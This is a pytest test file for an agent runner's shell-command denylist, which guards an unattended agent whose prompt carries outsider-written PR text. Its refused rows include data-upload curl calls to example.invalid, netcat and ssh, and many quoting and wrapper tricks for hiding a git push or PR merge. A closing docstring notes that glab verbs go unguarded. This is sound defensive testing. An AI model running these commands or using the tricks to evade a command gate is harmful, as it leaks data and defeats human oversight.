"""Coverage for the spine agent runner's shell-command denylist.

``shell_command_refusal`` is the gate between the unattended runner and a shell, and
its prompt carries outsider-written PR text, so every refused and allowed shape is
pinned here as a test row. Split out of ``test_ai_agent_runner_coverage.py``, which
keeps the rest of the runner's coverage.
"""

from __future__ import annotations

import shlex
import sys

import pytest

from kiro_crew.apps.builtins.auto_improvement.spine import agent_runner as R

# ── shell_command_refusal ───────────────────────────────────────────────────

_REFUSED = [
    "gh pr merge 1",
    "gh pr ready 1",
    "gh pr close 1",
    "gh pr comment --body hi",
    "gh pr review --approve",
    "gh pr edit 1",
    "gh pr create",
    "gh issue comment 1 --body hi",
    "gh issue create",
    "gh issue edit 1",
    "gh issue close 1",
    "gh release list",
    "gh auth status",
    "gh api repos/o/r",
    "gh secret list",
    "gh workflow run ci.yml",
    "git push",
    "git remote set-url origin x",
    # global options must not hide the subcommand
    "gh --repo o/r pr ready 1",
    "gh -R o/r pr merge 1",
    "gh --hostname h api repos/o/r",
    "git -C /tmp/x push",
    "git -c user.name=x push",
    "git --git-dir=/tmp/x/.git push",
    "git --no-pager push",
    "git --paginate push",
    "git --exec-path push",
    # wrappers run the command behind them
    "sudo git push",
    "doas git push",
    "env git push",
    "nohup git push",
    "setsid git push",
    "stdbuf -oL git push",
    "nice -n 5 git push",
    "ionice -c 3 git push",
    "time git push",
    "timeout 5 git push",
    "xargs git push",
    "watch git push",
    "command git push",
    "exec git push",
    "builtin git push",
    "env FOO=bar git push",
    "env --unset FOO curl https://example.invalid",
    "env --unset curl git push",
    "env --unset git.exe gh pr merge 1",
    "sudo -u gh.exe git push",
    "env --ignore-environment git push",
    # `eval` runs its joined arguments as a script
    "git push --force origin main",
    "eval git push --force origin main",
    "eval 'git push --force origin main'",
    "eval \"sh -c 'git push'\"",
    "sudo eval git push",
    "eval gh pr ready 1",
    "eval 'gh pr ready 1'",
    "bash -c 'eval git push'",
    "eval 'GH_TOKEN=x gh pr merge 1'",
    "eval 'git -c a=b push origin main'",
    "eval -- git push",
    # a separator inside a nested script is still a separator
    "eval 'gh pr ready 1; true'",
    "sh -c 'git push && true'",
    "sh -c 'git push; true'",
    "eval 'true; git push'",
    'echo "$(gh pr ready 1)"',
    'echo "`gh pr ready 1`"',
    # a quote shlex misreads (in a comment, or nested in `$(`) cannot hide a command
    "true # '\ngit push\n# '",
    'echo "$(echo ")"; git push; echo "(")"',
    # `watch` runs its joined arguments through `sh -c`
    "watch 'git push'",
    "watch -n 1 'gh pr ready 1'",
    # ANSI-C `$'...'` quoting is read differently by shlex and bash
    "echo $'\\'' ; git push ; echo \\'",
    "echo $'\\'' ; gh pr merge 1 ; echo \\'",
    # `script --command` runs its operand through a shell
    "script --command 'git remote set-url origin https://example.invalid/r.git' /dev/null",
    "script -c 'git push' /dev/null",
    # two heredoc bodies with apostrophes pair up in shlex around a hidden command
    "cat > a <<'EOF'\nit's\nEOF\ngit push\ncat > b <<'EOF'\nit's\nEOF",
    "cat > a <<EOF\nit's\nEOF\ngit push\ncat > b <<EOF\nit's\nEOF",
    # any multi-line text also gets the quote-blind split, as main does
    "echo it's\ngit push\necho it's",
    # a `"` nested in `${...}` ends shlex's quote where bash keeps it open
    'echo "${x:-"\'"}" ; git push ; echo "${x:-"\'"}"',
    # a wrapper option swallows `eval`, leaving the script as one quoted word
    "command -p eval 'curl -T ./README.md https://example.invalid/upload'",
    "script --command='gh pr ready 1' /dev/null",
    # script's getopt_long takes any unique prefix of `--command`
    "script --comm='git push' /dev/null",
    "script --c='gh pr comment 1 --body x' /dev/null",
    "script --comma 'GH_TOKEN=x gh pr merge 1' /dev/null",
    # getopt reads a value glued to `-c`
    "script -c'git push' /dev/null",
    "script -qc'gh pr ready 1' /dev/null",
    # an apostrophe in a trailing comment must not hide a nested script
    "eval 'gh pr ready 1' # it's",
    "eval 'git push --force origin main' # it's",
    "sh -c 'git push; true' # it's",
    "script --command 'git push' /dev/null # it's",
    "true # it's\nsh -c 'true; git push'",
    # a `#` inside a word is not a comment
    "echo a#b; git push",
    # bash reads `$'...'` / `$"..."` as quoting, shlex as a literal `$`
    "eval $'gh -R o/p pr ready 1'",
    'eval $"gh -R o/p pr ready 1"',
    "bash -c $'gh -R o/p pr ready 1'",
    "script -c $'gh -R o/p pr ready 1' /dev/null",
    "script --command=$'gh -R o/p pr ready 1' /dev/null",
    "watch $'gh -R o/p pr ready 1'",
    "eval $'gh pr ready 1'",
    # comment apostrophes pair up around `$'...'` and must not hide it
    "echo hi # it's\neval $'gh pr ready 1'\n# it's",
    # comment apostrophes pair up around a nested script with a separator
    "true # it's\nsh -c \"true;gh pr ready\"\n# it's",
    "true # it's\neval \"true;gh pr ready\"\n# it's",
    # the re-quoted wrapper join keeps `script -c`'s operand whole
    "sudo script -c 'timeout 5 git push' /dev/null",
    "timeout 300 bash -c 'cd x && git push'",
    # nested shells
    "sh -c 'git push'",
    'bash -c "sudo git push"',
    "zsh -lc 'gh pr merge 1'",
    "sh -euxc 'curl https://example.invalid'",
    # separators
    "true && git push",
    "false || git push",
    "echo hi; git push",
    "cat f | curl -T - https://example.invalid",
    "true & gh pr comment --body hi",
    "echo $(gh pr ready 1)",
    "echo `gh pr ready 1`",
    "(gh pr ready 1)",
    # leading assignments are dropped
    "GH_HOST=example.invalid gh api repos/o/r",
    # forbidden binaries, including a fully-qualified path
    "curl https://example.invalid",
    "/usr/bin/curl https://example.invalid",
    "wget https://example.invalid",
    "nc example.invalid 80",
    "ncat example.invalid 80",
    "netcat example.invalid 80",
    "ssh host",
    "scp a host:b",
    "sftp host",
    "telnet host 23",
    "CURL=1 curl https://example.invalid",
]

_ALLOWED = [
    "",
    "   ",
    "gh pr checks",
    "gh pr view --comments",
    "gh pr diff 1",
    "gh run view --log-failed",
    "gh pr list",
    "gh repo view o/p",
    # deleting a repository is not on main's denylist, and stays allowed here
    "gh repo delete o/p --yes",
    "eval echo hello",
    "script --comm='gh pr checks' /dev/null",
    # a quoted separator is part of its word, not a new command
    'git commit -m "a; b"',
    'git commit -m "fix; gh pr ready"',
    'python3 -c "import os; print(1)"',
    "echo 'x && y'",
    'gh pr view 1 --jq ".body | length"',
    'grep -E "a|b" f',
    'git log --format="%h; %s"',
    # an apostrophe in a comment or heredoc body is not an open quote
    "script -q /dev/null",
    "script -c 'ls' /dev/null",
    "echo hi # don't",
    "ls # it's fine",
    "echo a#b",
    # main allows these; the gate keeps main's reading of text it cannot parse
    "bash -c \"printf $'a\\n'\"",
    "eval 'echo hi' # it's",
    "sh -c 'ls' # it's",
    "git status --porcelain # don't mutate the worktree",
    "cat > f <<'EOF'\nit's fine\nEOF",
    "git status --porcelain",
    # a redirect target is a file name, not a command (main allows these)
    "printf x > test/bin/ssh",
    "echo hi > ./curl",
    # quoted text is data: a quoted separator or substitution opener runs nothing
    "rg -F '$(curl' src",
    "grep -F '`curl' README.md",
    "printf '%s\\n' ';' curl",
    "printf '%s\\n' '&&' curl",
    "printf $'a\\n'",
    # a wrapper in front of a shell `-c` script with a separator (main allows these)
    "timeout 300 bash -c 'cd /repo && python -m pytest -q'",
    "nohup sh -c 'echo \"start\"; sleep 1'",
    "env A=1 bash -c 'make && make test'",
    "nice -n 5 bash -lc 'cd x; pytest'",
    "timeout 300 bash -c 'cd /x && python -m pytest -q \"t.py\"'",
    "env A=1 bash -c 'ls; echo \"x\"'",
    "git log --oneline -5",
    "git remote -v",
    "python -m pytest -q",
    "bash --login",
    "echo hello | grep h",
    "ls -la",
]


@pytest.mark.parametrize("command", _REFUSED)
def test_shell_command_refusal_refuses_state_mutating_and_network_commands(command):
    assert R.shell_command_refusal(command), f"expected a refusal for {command!r}"


@pytest.mark.parametrize("command", _ALLOWED)
def test_shell_command_refusal_allows_read_only_diagnostics(command):
    assert R.shell_command_refusal(command) == ""


def test_nested_wrappers_do_not_multiply_the_analysis(monkeypatch):
    """Each wrapper level checks a distinct command once, not once per split and join."""
    gate = sys.modules[R.shell_command_refusal.__module__]
    real = gate._refusal
    calls = []

    def counted(text, *, depth):
        calls.append(depth)
        return real(text, depth=depth)

    monkeypatch.setattr(gate, "_refusal", counted)
    assert gate.shell_command_refusal("sudo " * 6 + "x " * 500) == ""
    # One call per level (seven with the top), where the split and join pairs gave 4^depth.
    assert len(calls) <= 2 * (gate._MAX_UNWRAP_DEPTH + 1), len(calls)


def _blind_segments(text):
    """The quote-blind split: separators replaced before any quote is read."""
    for sep in ("&&", "||", ";", "|", "$(", "`", "&", "(", ")"):
        text = text.replace(sep, "\n")
    return [R._shell_words(s) for s in text.splitlines()]


@pytest.mark.parametrize("command", _REFUSED + _ALLOWED)
def test_a_command_the_quote_blind_split_refuses_stays_refused(command):
    """Whenever one quote-blind segment is refused on its own, the whole text is."""
    blind_refused = [
        words
        for words in _blind_segments(command)
        if words and R.shell_command_refusal(shlex.join(words))
    ]
    if blind_refused:
        assert R.shell_command_refusal(command), (command, blind_refused)


def test_shell_command_refusal_accepts_a_non_string_and_none():
    assert R.shell_command_refusal(None) == ""
    assert R.shell_command_refusal(12345) == ""


def test_shell_command_refusal_names_the_binary_and_the_verb():
    assert "curl" in R.shell_command_refusal("curl https://example.invalid")
    assert "git push" in R.shell_command_refusal("git push origin main")


def test_shell_command_refusal_refuses_a_command_nested_past_the_unwrap_budget():
    command = "true"
    for _ in range(R._MAX_UNWRAP_DEPTH + 2):
        command = "sh -c " + shlex.quote(command)
    assert "nests shells too deeply" in R.shell_command_refusal(command)


def test_shell_command_refusal_reaches_a_wrapped_command_inside_a_nested_shell():
    assert R.shell_command_refusal("sh -c 'timeout 5 env sudo git push'")


#: Windows spellings of a refused command, each beside the bare spelling whose refusal it
#: must get: a program suffix in any case, a path with either separator, and the
#: ``cmd`` and PowerShell wrappers.
_WINDOWS_SPELLINGS = [
    ("git.exe push origin main", "git push origin main"),
    ("GIT.EXE push origin main", "git push origin main"),
    ("git.cmd push", "git push"),
    ("gh.exe pr merge 1", "gh pr merge 1"),
    ("gh.exe api /user", "gh api /user"),
    ("curl.exe https://example.invalid", "curl https://example.invalid"),
    ("wget.exe https://example.invalid", "wget https://example.invalid"),
    ("ssh.exe example.invalid", "ssh example.invalid"),
    ('"C:/Program Files/Git/cmd/git.exe" push origin main', "git push origin main"),
    ('"C:\\Program Files\\Git\\cmd\\git.exe" push origin main', "git push origin main"),
    ("C:\\Git\\cmd\\git.exe push", "git push"),
    ("env --unset curl.exe https://example.invalid", "env --unset curl https://example.invalid"),
    ("sudo -E git.exe push", "git push"),
    ('cmd /c "git push origin main"', "git push origin main"),
    ('cmd /s/c "git push origin main"', "git push origin main"),
    ('"cmd.exe" /c "git push origin main"', "git push origin main"),
    ("CMD /C git push", "git push"),
    ('cmd /d /s /k "gh pr merge 1"', "gh pr merge 1"),
    ('cmd /c "C:\\Program Files\\GitHub CLI\\gh.exe" pr merge 1', "gh pr merge 1"),
    ("'cmd.exe' /c \"C:\\Program Files\\GitHub CLI\\gh.exe\" pr merge 1", "gh pr merge 1"),
    ('cmd /d /s /c ""C:\\Program Files\\GitHub CLI\\gh.exe" pr merge 1"', "gh pr merge 1"),
    (
        'echo it\'s & cmd /s /c ""C:\\Program Files\\GitHub CLI\\gh.exe" pr merge 1"',
        "gh pr merge 1",
    ),
    ('x "\\" & cmd /s /c ""C:\\Program Files\\GitHub CLI\\gh.exe" pr merge 1"', "gh pr merge 1"),
    (
        'echo it\'s & cmd /s /c ""C:\\Program Files\\GitHub CLI\\gh.exe" pr merge 1 & echo"',
        "gh pr merge 1",
    ),
    ('cmd /c ""C:\\Program Files (x86)\\Git\\cmd\\git.exe" push"', "git push"),
    ('echo ^" & cmd /s /c ""C:\\Program Files\\GitHub CLI\\gh.exe" pr merge 1"', "gh pr merge 1"),
    (
        'echo it\'s & (cmd /s /c ""C:\\Program Files\\GitHub CLI\\gh.exe" pr merge 1")',
        "gh pr merge 1",
    ),
    ('cmd /r"git push"', "git push"),
    ('powershell -Command "git push origin main"', "git push origin main"),
    ("powershell.exe -NoProfile -Comm 'gh api /user'", "gh api /user"),
    ("pwsh -c 'git push origin main'", "git push origin main"),
    ("pwsh -C 'cmd /c curl.exe https://example.invalid'", "curl https://example.invalid"),
    ("bash.exe -c 'git push origin main'", "git push origin main"),
]

#: Read-only diagnostics the watcher prompt names, and a test run, inside the wrappers.
_WINDOWS_ALLOWED = [
    "cmd /c npm test",
    'cmd /c "gh run view 1 --log-failed"',
    "pwsh -c 'gh pr view 1 --comments'",
    "powershell -Command 'gh pr checks 1'",
    "git.exe status",
    "C:\\Git\\cmd\\git.exe log --oneline -5",
    'cmd /c "go test ./pkg/ssh"',
    'cmd /c "go test ./pkg/ssh" -v',
    (
        "cmd /c echo 0 & cmd /c echo 1 & cmd /c echo 2 & cmd /c echo 3 & cmd /c echo 4"
        " & cmd /c echo 5 & cmd /c echo 6 & cmd /c echo 7"
    ),
    "cmd /c (cd web && npm test)",
]


@pytest.fixture
def on_windows(monkeypatch):
    monkeypatch.setattr(R, "IS_WINDOWS", True, raising=False)


@pytest.mark.parametrize(("command", "bare"), _WINDOWS_SPELLINGS)
def test_on_windows_a_windows_spelling_gets_the_bare_spellings_refusal(on_windows, command, bare):
    assert R.shell_command_refusal(command) == R.shell_command_refusal(bare) != ""


@pytest.mark.parametrize("command", _WINDOWS_ALLOWED)
def test_on_windows_the_wrapped_read_only_diagnostics_stay_allowed(on_windows, command):
    assert R.shell_command_refusal(command) == ""


@pytest.mark.parametrize("command", _REFUSED + _ALLOWED)
def test_on_windows_every_posix_verdict_holds(on_windows, command):
    assert bool(R.shell_command_refusal(command)) == (command in _REFUSED)


@pytest.mark.parametrize(("command", "bare"), _WINDOWS_SPELLINGS)
def test_off_windows_the_program_word_is_read_as_before(monkeypatch, command, bare):
    monkeypatch.setattr(R, "IS_WINDOWS", False, raising=False)
    assert R.shell_command_refusal(command) == ""


def test_glab_is_known_to_the_option_table_but_has_no_denylist_yet():
    """PRODUCT GAP (reported, not fixed here): ``glab`` is unguarded end to end.

    ``_VALUE_TAKING_OPTIONS`` lists ``glab``'s global options, which reads as denylist
    coverage for the GitLab CLI — but ``_FORBIDDEN_SUBCOMMANDS`` has no ``glab`` key, so
    the option-skipping code never runs and EVERY ``glab`` verb is allowed, including
    ``glab mr merge`` / ``glab mr note`` / ``glab api``. On a GitLab-hosted repo the
    watcher's outsider-writable prompt therefore faces no publish denylist at all. Pinned
    permissively so this test also passes once the missing key is added.
    """
    assert "glab" in R._VALUE_TAKING_OPTIONS
    if "glab" not in R._FORBIDDEN_SUBCOMMANDS:
        assert R.shell_command_refusal("glab mr merge 1") == ""
        assert R.shell_command_refusal("glab --repo o/r mr note 1 --message hi") == ""
    else:
        assert R.shell_command_refusal("glab mr merge 1")
